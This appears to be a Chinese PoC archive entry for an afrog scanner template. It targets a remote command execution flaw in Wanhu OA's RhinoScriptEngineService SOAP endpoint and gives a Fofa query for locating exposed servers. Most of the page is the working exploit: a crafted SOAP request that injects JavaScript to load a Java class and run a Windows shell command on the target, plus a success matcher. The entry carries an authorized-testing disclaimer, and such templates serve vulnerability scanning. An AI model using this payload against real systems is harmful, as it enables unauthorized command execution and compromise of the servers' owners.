---
title: 'wanhu-oa-rhinoscript-engineservice-rce: 万户OA-RhinoScriptEngineService命令执行'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: wanhu oa rhinoscript engineservice
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-rhinoscript-engineservice-rce.yaml
biupoc_url: https://poc.biu.life/ti/PR4FstGnYrHpPgsguSzuCeaIyKcaYtvGabkwukAoMo-_CriYbMQXsp9X483AKQ8Ldqq8bbrTC1q0MkUzmQ5s4XEtxxtHP5PEuhC-nfMq463EEXuHRWyTABepMy-u7GApEO0
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-RhinoScriptEngineService%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2529753.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E4%B8%87%E6%88%B7OA-RhinoScriptEngineService%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6233.html
- https://cn-sec.com/archives/2570901.html
- https://blog.csdn.net/qq_40550150/article/details/137149689
---

# wanhu-oa-rhinoscript-engineservice-rce: 万户OA-RhinoScriptEngineService命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PR4FstGnYrHpPgsguSzuCeaIyKcaYtvGabkwukAoMo-_CriYbMQXsp9X483AKQ8Ldqq8bbrTC1q0MkUzmQ5s4XEtxxtHP5PEuhC-nfMq463EEXuHRWyTABepMy-u7GApEO0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wanhu oa rhinoscript engineservice
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-rhinoscript-engineservice-rce

info:
  name: 万户OA-RhinoScriptEngineService命令执行
  author: zan8in
  severity: critical
  verified: true
  description: |
    Fofa: app="万户网络-ezOFFICE"
  reference:
    - https://github.com/zan8in/wy876-POC/blob/main/%E4%B8%87%E6%88%B7OA-RhinoScriptEngineService%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  tags: wanhu,rce
  created: 2024/02/29

rules:
  r0:
    request:
      method: POST
      path: //defaultroot/services/./././RhinoScriptEngineService
      headers:
        Content-Type: text/xml;charset=UTF-8
        SOAPAction: '""'
      body: |
        <?xml version='1.0' encoding='UTF-8'?>
         <soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:jav="http://javascript.script.sun.com">
           <soapenv:Body>
             <eval xmlns="http://127.0.0.1:8080/services/scriptEngine">
               <arg0 xmlns="">
                 <![CDATA[
                 try {
                 load("nashorn:Moziilla_compat.js");
                 } catch (e) {
                 }
                 importPackage(Packages.java.io);
                 importPackage(Packages.java.lang);
                 importPackage(Packages.java.util);
                 importPackage(Packages.java.net);

                 new URLClassLoader([new File('../server').toURL()]).loadClass('Test12').getConstructor([Class.forName("java.lang.String")]).newInstance(["type C:\\Windows\\win.ini"]).toString()

                 ]]>
               </arg0>
               <arg1 xmlns="" xsi:type="urn:SimpleScriptContext" xmlns:urn="urn:beanservice">
               </arg1>
             </eval>
           </soapenv:Body>
         </soapenv:Envelope>
    expression: response.status == 200 && response.body.bcontains(b'soapenv:Envelope') && response.body.bcontains(b'bit app support')
expression: r0()
```

独立文件：[`pocs/2025/2025_wanhu-oa-rhinoscript-engineservice-rce-万户oa-rhinoscriptengineservice命令执行.yaml`](../../pocs/2025/2025_wanhu-oa-rhinoscript-engineservice-rce-万户oa-rhinoscriptengineservice命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-rhinoscript-engineservice-rce.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-RhinoScriptEngineService%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2529753.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E4%B8%87%E6%88%B7OA-RhinoScriptEngineService%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6233.html
- https://cn-sec.com/archives/2570901.html
- https://blog.csdn.net/qq_40550150/article/details/137149689
